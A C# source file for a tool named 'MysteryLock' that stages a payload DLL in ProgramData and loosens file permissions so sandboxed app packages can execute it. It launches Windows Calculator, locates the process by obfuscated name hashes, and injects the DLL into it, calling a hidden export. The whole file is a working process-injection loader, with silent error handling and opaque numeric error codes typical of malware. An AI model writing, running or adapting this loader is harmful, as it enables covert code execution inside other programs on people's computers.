using System.ComponentModel;
using System.Diagnostics;
using System.Security.AccessControl;
using System.Security.Principal;

namespace HMysteryLock;

public static class LockHost
{
    private const string ExportName = "_icall_0";
    private static readonly string StageDirectory = Path.Combine(
        Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
        "MysteryLock");

    public static int Run(string[] args)
    {
        try
        {
            string inputPayloadPath = ResolvePayloadPath(args);
            string stagedPayloadPath = StagePayload(inputPayloadPath);

            HashSet<int> existingPids = SnapshotTargetProcessIds();

            LaunchCalculator();

            using Process targetProcess = WaitForCalculatorProcess(existingPids, TimeSpan.FromSeconds(20));
            RemoteInjector.WaitForRemoteModule(targetProcess.Id, FnvHash.CalculatorAppDll, TimeSpan.FromSeconds(15));

            return RemoteInjector.InjectAndCall(targetProcess.Id, stagedPayloadPath, ExportName, StageDirectory) == 0 ? 0 : 1;
        }
        catch
        {
            return 1;
        }
    }

    private static void LaunchCalculator()
    {
        ProcessStartInfo startInfo = new("calc")
        {
            UseShellExecute = true,
        };

        Process.Start(startInfo);
    }

    private static string ResolvePayloadPath(string[] args)
    {
        string payloadPath = args.Length > 0
            ? Path.GetFullPath(args[0])
            : Path.Combine(AppContext.BaseDirectory, "MysteryLock.dll");

        if (!File.Exists(payloadPath))
        {
            throw new FileNotFoundException("10001");
        }

        return payloadPath;
    }

    private static string StagePayload(string sourcePath)
    {
        Directory.CreateDirectory(StageDirectory);
        EnsureDirectoryAcl(StageDirectory);

        string stagedPath = Path.Combine(StageDirectory, Path.GetFileName(sourcePath));
        File.Copy(sourcePath, stagedPath, overwrite: true);
        EnsureFileAcl(stagedPath);

        return stagedPath;
    }

    private static void EnsureDirectoryAcl(string directoryPath)
    {
        DirectoryInfo directoryInfo = new(directoryPath);
        DirectorySecurity security = directoryInfo.GetAccessControl();
        SecurityIdentifier allApplicationPackages = new("S-1-15-2-1");
        FileSystemAccessRule rule = new(
            allApplicationPackages,
            FileSystemRights.Modify | FileSystemRights.ReadAndExecute,
            InheritanceFlags.ContainerInherit | InheritanceFlags.ObjectInherit,
            PropagationFlags.None,
            AccessControlType.Allow);

        security.AddAccessRule(rule);
        directoryInfo.SetAccessControl(security);
    }

    private static void EnsureFileAcl(string filePath)
    {
        FileInfo fileInfo = new(filePath);
        FileSecurity security = fileInfo.GetAccessControl();
        SecurityIdentifier allApplicationPackages = new("S-1-15-2-1");
        FileSystemAccessRule rule = new(
            allApplicationPackages,
            FileSystemRights.ReadAndExecute,
            InheritanceFlags.None,
            PropagationFlags.None,
            AccessControlType.Allow);

        security.AddAccessRule(rule);
        fileInfo.SetAccessControl(security);
    }

    private static Process WaitForCalculatorProcess(HashSet<int> existingPids, TimeSpan timeout)
    {
        Stopwatch stopwatch = Stopwatch.StartNew();

        while (stopwatch.Elapsed < timeout)
        {
            Process[] candidates = Process.GetProcesses()
                .Where(IsTargetProcess)
                .ToArray();

            Process? fresh = candidates
                .Where(process => !existingPids.Contains(process.Id))
                .OrderByDescending(TryGetStartTimeUtc)
                .FirstOrDefault();

            if (fresh is not null)
            {
                return fresh;
            }

            Process? newest = candidates
                .OrderByDescending(TryGetStartTimeUtc)
                .FirstOrDefault();

            if (newest is not null)
            {
                return newest;
            }

            Thread.Sleep(250);
        }

        throw new TimeoutException("10002");
    }

    private static HashSet<int> SnapshotTargetProcessIds()
    {
        return Process.GetProcesses()
            .Where(IsTargetProcess)
            .Select(process => process.Id)
            .ToHashSet();
    }

    private static bool IsTargetProcess(Process process)
    {
        try
        {
            return FnvHash.OrdinalIgnoreCase(process.ProcessName) == FnvHash.CalculatorApp;
        }
        catch (Win32Exception)
        {
            return false;
        }
        catch (InvalidOperationException)
        {
            return false;
        }
    }

    private static DateTime TryGetStartTimeUtc(Process process)
    {
        try
        {
            return process.StartTime.ToUniversalTime();
        }
        catch (Win32Exception)
        {
            return DateTime.MinValue;
        }
        catch (InvalidOperationException)
        {
            return DateTime.MinValue;
        }
    }
}
